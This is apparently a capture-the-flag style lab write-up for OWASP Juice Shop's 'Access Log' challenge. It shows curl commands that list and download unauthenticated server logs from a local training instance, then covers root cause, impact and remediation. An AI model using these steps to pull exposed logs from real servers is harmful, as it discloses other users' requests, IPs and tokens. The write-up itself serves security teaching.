# A09 — Security Logging and Alerting Failures

> The server's access logs are published at a public URL — anyone can download them, and nothing alerts when they do.

| | |
|---|---|
| **OWASP Top 10:2025** | A09 — Security Logging and Alerting Failures *(best-fit mapping)* |
| **Juice Shop challenge(s)** | Access Log (⭐⭐⭐⭐) |
| **Vulnerability class** | Sensitive log exposure / no monitoring on access |
| **Tool used** | `curl` |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
This category is usually about *too little* logging/alerting. The flip side — which Juice Shop demonstrates — is logging done **insecurely**: security-relevant logs are stored where anyone can read them, and nothing detects or alerts when they're accessed. Either way, the monitoring pipeline fails its job.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)). No authentication required.

## 3. Reconnaissance — how you find it
1. Support/operations paths are a common soft spot. Try the support area, then its logs sub-path: `/support`, `/support/logs/`.
2. Content discovery (`ffuf`/`dirb`) against the root would also surface `support`.

## 4. Exploitation — step by step

### Step 1 — Request the logs directory
```bash
curl -s http://localhost:3000/support/logs/
```
A directory listing comes back with no authentication — the logs are world-readable.

### Step 2 — Enumerate the log files
```bash
curl -s http://localhost:3000/support/logs/ | grep -oE 'href="[^"]+"'
```
Output:
```
href="./.."
href="."
href="access.log.2026-12-27"
href="audit.json"
```
Both the daily **access log** and an **audit JSON** are downloadable.

### Step 3 — Download the access log
```bash
curl -s http://localhost:3000/support/logs/access.log.2026-12-27 | head
```
Output (sample lines):
```
::ffff:172.17.0.1 - - [27/Dec/2026:08:33:15 +0000] "GET /rest/products/search?q=test HTTP/1.1" 500 ...
::ffff:172.17.0.1 - - [27/Dec/2026:09:25:45 +0000] "GET /rest/products/search?q=test' ... " 500 ...
```
Real request lines — methods, paths (including others' activity), source IPs, user-agents — freely retrievable. Fetching the access log solves **Access Log**.

### Step 4 — Why it's also an *alerting* failure
Downloading the logs produced no block, challenge, or alert. If logs are public **and** scraping them raises no signal, the detection side is broken too — an attacker reads the audit trail (or tampers upstream) unnoticed.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Access Log"])'
# -> ['Access Log']
```

## Screenshot
![A09 — world-readable server logs over curl](../screenshots/a09-cli.png)

## 6. Root cause
Log files are written into a web-served directory (`/support/logs`) with directory listing on and no access control, and there is no monitoring/alerting on their retrieval.

## 7. Impact
Disclosure of the audit trail: other users' request patterns, IPs, and potentially sensitive query strings or tokens that end up in logs — useful for reconnaissance and for an attacker to check whether they've been noticed.

## 8. Remediation
- Store logs **outside the web root**, restricted to authorized operators.
- Ship logs to a central, access-controlled system (SIEM); never expose them over HTTP.
- **Alert** on security events and on access to sensitive resources; log auth failures, access-control denials, and input-validation failures with enough context to investigate.

## References
- OWASP Top 10: A09 Security Logging and Monitoring Failures
- CWE-532: Insertion of Sensitive Information into Log File
